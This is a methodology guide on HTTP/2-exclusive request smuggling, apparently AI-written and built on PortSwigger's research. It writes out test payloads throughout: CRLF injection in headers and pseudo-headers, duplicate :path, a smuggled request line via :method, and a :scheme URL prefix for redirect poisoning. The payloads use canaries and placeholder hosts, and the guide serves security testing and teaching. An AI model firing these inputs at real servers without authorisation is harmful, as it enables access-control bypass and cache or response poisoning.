# HTTP/2-Exclusive Request Smuggling Vectors

HTTP/2 is a binary protocol and does not use the same textual request syntax as HTTP/1.1. When an HTTP/2 frontend downgrades a request to HTTP/1.1, it must translate HTTP/2 headers and pseudo-headers into an HTTP/1.1 request line and headers.

This translation creates additional attack surfaces because the **frontend may interpret the HTTP/2 message differently from the HTTP/1.1 backend**.

PortSwigger identifies several HTTP/2-specific vectors:

- CRLF injection into header values
- Injection via header names
- Ambiguous `:authority` / `Host`
- Duplicate `:path`
- Injection into `:method`
- Injection into `:scheme`
- CRLF injection into `:path` or `:method`

[PortSwigger: HTTP/2-exclusive vectors](https://portswigger.net/web-security/request-smuggling/advanced/http2-exclusive-vectors?utm_source=chatgpt.com)

> **Important:** Not every HTTP/2 discrepancy is request smuggling. A useful testing sequence is:
>
> 1. Can the HTTP/2 frontend accept the unusual value?
> 2. What HTTP/1.1 request does the frontend generate?
> 3. Does the backend interpret that generated request differently?
> 4. Can that difference produce request splitting, request tunnelling, request smuggling, or another security impact?

---

## 1. Normal HTTP/2 Header Values

### What is possible?

Normal HTTP/2 header **values** can sometimes contain CRLF sequences that are prohibited by the HTTP/2 specification but accepted by vulnerable implementations.

After HTTP/2 → HTTP/1.1 downgrading, the CRLF can become an actual HTTP/1.1 delimiter.

For example:

```text
HTTP/2 frontend:

X-Test: hello\r\n
X-Injected: canary
```

could become:

```http
HTTP/1.1 backend:

X-Test: hello
X-Injected: canary
```

This can potentially be used for:

- Header injection
- Request splitting
- Request tunnelling
- H2 request smuggling
- Manipulation of `Content-Length` / `Transfer-Encoding`
- Response queue poisoning

### Basic discrepancy test

Start with a harmless header injection:

```http
GET / HTTP/2
Host: vulnerable.example
X-Test: hello\r\nX-Injected: defaultz-canary
```

The important question is whether the backend receives:

```http
X-Test: hello
X-Injected: defaultz-canary
```

rather than one ordinary header.

### Splitting test

If the application accepts CRLF in the header value, the next controlled test is whether you can terminate the HTTP/1.1 headers and create another request:

```http
GET / HTTP/2
Host: vulnerable.example
X-Test: hello\r\n\r\nGET /defaultz-canary HTTP/1.1\r\nHost: vulnerable.example
```

The key observation is **not simply that the request succeeds**.

You want evidence that the downgraded backend actually interpreted:

```http
GET /defaultz-canary HTTP/1.1
```

as a separate HTTP/1.1 request.

---

# 2. HTTP/2 Header Names

This is different from injecting into a header value.

### What is possible?

HTTP/1.1 uses `:` to separate a header name from its value:

```http
X-Test: hello
```

HTTP/2 represents headers differently, so a malformed HTTP/2 header name can potentially contain characters that would have special meaning after downgrading.

PortSwigger demonstrates the concept using a header name containing `:` and CRLF.

For example, conceptually:

```text
HTTP/2:

foo: bar\r\n Transfer-Encoding: chunked\r\n X:
```

can become something resembling:

```http
HTTP/1.1:

Foo: bar
Transfer-Encoding: chunked
X:
```

### Basic discrepancy test

A safe first probe is to attempt to inject another header:

```text
HTTP/2 header name:

X-Test: hello\r\nX-Injected
```

The resulting HTTP/1.1 representation would theoretically resemble:

```http
X-Test: hello
X-Injected: <value>
```

The test is successful only if the downstream server treats the injected portion as a **separate header**.

### Why this matters

If you can introduce a header that the HTTP/2 frontend did not recognize as an independent header, you may be able to bypass frontend filtering.

For example, a frontend might reject:

```http
Transfer-Encoding: chunked
```

but fail to recognize that the same header will appear after HTTP/2 downgrading.

This can potentially become an H2.TE-style request-smuggling vector.

---

# 3. `:authority`

### What is possible?

`:authority` is approximately the HTTP/2 equivalent of the HTTP/1.1 `Host` header.

However, HTTP/2 can also contain an ordinary:

```text
host
```

header.

Therefore, a downgrade implementation may potentially produce two HTTP/1.1 Host headers.

### Discrepancy test

Send:

```http
GET / HTTP/2
:method: GET
:path: /
:scheme: https
:authority: vulnerable.example
host: canary.example
```

Conceptually, the downgraded request could become:

```http
GET / HTTP/1.1
Host: vulnerable.example
Host: canary.example
```

### What to look for

Determine whether different components use different Host values.

For example:

```text
Frontend validation → vulnerable.example
Backend routing     → canary.example
URL generation      → vulnerable.example
```

A discrepancy between those components can produce Host-header attacks or security-control bypasses.

This is **not inherently request splitting**. It is primarily an ambiguity/routing test.

---

# 4. `:path`

`:path` is fundamentally different from a normal header because it participates in construction of the HTTP/1.1 request line.

### What is possible?

A particularly interesting HTTP/2 feature is the possibility of supplying duplicate `:path` pseudo-headers:

```text
:method     POST
:path       /anything
:path       /admin
:authority  vulnerable.example
```

This is impossible to represent in the same way using a conventional HTTP/1.1 request line.

### Basic discrepancy test

Send:

```text
HTTP/2:

:method: GET
:path: /public
:path: /defaultz-canary
:authority: vulnerable.example
```

Then determine which path is used by:

```text
1. Frontend access-control validation
2. Backend routing
3. Application logic
```

A vulnerability exists if, for example:

```text
Frontend validates → /public
Backend routes     → /defaultz-canary
```

### CRLF injection into `:path`

`:path` can also become interesting when the HTTP/2 frontend directly incorporates it into the HTTP/1.1 request line.

For example:

```text
:path:

/example HTTP/1.1\r\n
X-Injected: defaultz-canary
```

The resulting HTTP/1.1 representation could resemble:

```http
GET /example HTTP/1.1
X-Injected: defaultz-canary HTTP/1.1
Host: vulnerable.example
```

The important detail is that you must account for the HTTP/1.1 syntax automatically added during downgrading.

You cannot simply insert:

```text
/example\r\n
```

because the resulting HTTP/1.1 request line may become invalid.

PortSwigger specifically notes that the resulting request must contain:

```text
<method> + space + <path> + space + HTTP/1.1
```

before the first injected CRLF.

---

# 5. `:method`

`:method` is especially interesting because it is written at the beginning of the downgraded HTTP/1.1 request.

Normally:

```text
:method: GET
```

becomes:

```http
GET / HTTP/1.1
```

### What is possible?

If a server accepts spaces inside `:method`, you can potentially manipulate the HTTP/1.1 request line.

For example:

```text
:method: GET /defaultz-canary HTTP/1.1
:path: /anything
:authority: vulnerable.example
```

could result in something conceptually similar to:

```http
GET /defaultz-canary HTTP/1.1 /anything HTTP/1.1
Host: vulnerable.example
```

PortSwigger describes this as a way of creating an ambiguous HTTP/1.1 request line if the backend tolerates the trailing characters.

### Basic test

```text
:method: GET /defaultz-canary HTTP/1.1
:path: /anything
:scheme: https
:authority: vulnerable.example
```

Then observe:

```text
Frontend interpretation:
    GET /anything

Backend interpretation:
    GET /defaultz-canary
```

If the backend processes the injected path while the frontend believes it is validating `/anything`, you have a meaningful discrepancy.

---

# 6. `:scheme`

`:scheme` normally contains:

```text
http
```

or:

```text
https
```

Unlike the other pseudo-headers, `:scheme` is generally interesting because applications may use it when **constructing URLs**, redirects, canonical URLs, or other absolute URLs.

### What is possible?

Test whether arbitrary scheme-like values are accepted:

```text
:method: GET
:path: /defaultz-canary
:authority: vulnerable.example
:scheme: https://canary.example/poison?
```

A vulnerable application might construct something resembling:

```http
Location: https://canary.example/poison?://vulnerable.example/defaultz-canary
```

### What to look for

The useful discrepancy is:

```text
HTTP/2 :scheme
        ↓
frontend downgrade
        ↓
application URL construction
        ↓
unexpected Location / absolute URL
```

This is generally an **URL-generation / Host-header-style attack surface**, rather than classic CL.TE request smuggling.

PortSwigger demonstrates this exact class of behavior using an attacker-controlled URL prefix in `:scheme`.

---

# 7. `:status`

`:status` is different from the others.

It is a **response pseudo-header**, not a request pseudo-header.

```text
:status: 200
```

Therefore, it is not something you normally inject into an HTTP/2 request to test request smuggling.

For request-side testing:

```text
:status
```

→ **not applicable**

It becomes relevant when analyzing HTTP/2 responses and HTTP/2 → HTTP/1.1 response translation.

---

# 8. Putting the Tests Together

The following table is a useful mental model:

| HTTP/2 field | Interesting manipulation | Primary discrepancy |
|---|---|---|
| Normal header value | CRLF injection | Header injection / splitting |
| Header name | `:` + CRLF | Hidden headers after downgrade |
| `:authority` | Duplicate with `Host` | Host ambiguity |
| `:path` | Duplicate value | Routing vs validation |
| `:path` | CRLF injection | Request-line/header injection |
| `:method` | Spaces / request-line syntax | Request-line ambiguity |
| `:method` | CRLF injection | Request splitting / smuggling |
| `:scheme` | Arbitrary URL prefix | Redirect / URL generation |
| `:status` | Response only | Not a request-side vector |

---

# 9. How to Determine Whether It Is Actually Smuggling

An unusual HTTP/2 request is **not automatically request smuggling**.

Use this progression:

### Step 1 — Acceptance

Can the frontend accept the malformed HTTP/2 representation?

```text
HTTP/2
   ↓
Frontend
   ↓
Accepted?
```

If it returns a clean `400`, that particular vector may be blocked.

---

### Step 2 — Downgrade

Determine what the frontend appears to generate:

```text
HTTP/2 request
       ↓
HTTP/2 frontend
       ↓
HTTP/1.1 representation
       ↓
Backend
```

For example:

```http
HTTP/2

:method: GET
:path: /example HTTP/1.1\r\nX-Test: canary
```

might become approximately:

```http
GET /example HTTP/1.1
X-Test: canary HTTP/1.1
Host: vulnerable.example
```

The exact result depends on the frontend's rewriting behavior.

---

### Step 3 — Backend Interpretation

Look for evidence that the backend interpreted the resulting HTTP/1.1 bytes differently from the frontend.

For example:

```text
Frontend thinks:

GET /public

Backend receives:

GET /admin
```

or:

```text
Frontend sees:

X-Test: <value>

Backend sees:

X-Test: <value>
X-Injected: canary
```

---

### Step 4 — Determine the vulnerability class

A discrepancy can lead to different vulnerability classes:

```text
HTTP/2 parsing discrepancy
        │
        ├── Header injection
        │
        ├── Request splitting
        │
        ├── Request tunnelling
        │
        ├── H2.CL / H2.TE smuggling
        │
        ├── Response queue poisoning
        │
        ├── Access-control bypass
        │
        ├── Host-header attack
        │
        └── Cache poisoning
```

The important distinction is:

> **The malformed HTTP/2 request is the vector. The frontend/backend interpretation difference is the vulnerability mechanism. The resulting security impact determines what you actually report.**

---

# 10. Practical Testing Methodology

For each HTTP/2 field, start with a unique harmless canary:

```text
defaultz-h2-test-001
```

Then test one variable at a time.

For example:

```text
Baseline:

:method: GET
:path: /
:authority: vulnerable.example
```

Then:

```text
Test:

:method: GET
:path: /defaultz-h2-test-001
:authority: vulnerable.example
```

Then move to the specific manipulation for that field.

Avoid immediately combining multiple vectors such as:

```text
:method + :path + :authority + CRLF + Transfer-Encoding
```

because if the result changes, you won't know which parser behavior caused it.

A clean progression is:

```text
Baseline
   ↓
Single unusual field
   ↓
Observe frontend response
   ↓
Determine backend interpretation
   ↓
Confirm discrepancy
   ↓
Only then test security impact
```

This approach makes it much easier to distinguish a genuine HTTP/2 downgrade vulnerability from a malformed request that simply causes a `400 Bad Request`.

---

## Key takeaway

The most important thing to remember is that **each HTTP/2 field has a different role during downgrade**:

```text
Normal headers
    → become HTTP/1.1 headers

Header names
    → can potentially create additional HTTP/1.1 headers

:authority
    → becomes Host

:path
    → becomes the request path

:method
    → becomes the HTTP method / beginning of request line

:scheme
    → may influence URL construction

:status
    → exists only on responses
```

Therefore, you should not approach HTTP/2 testing as:

```text
"Where can I put CRLF?"
```

Instead, approach it as:

```text
"What does this HTTP/2 field become after downgrade,
and can I make the frontend and backend disagree about it?"
```

That is the core idea behind the HTTP/2-exclusive request-smuggling vectors.
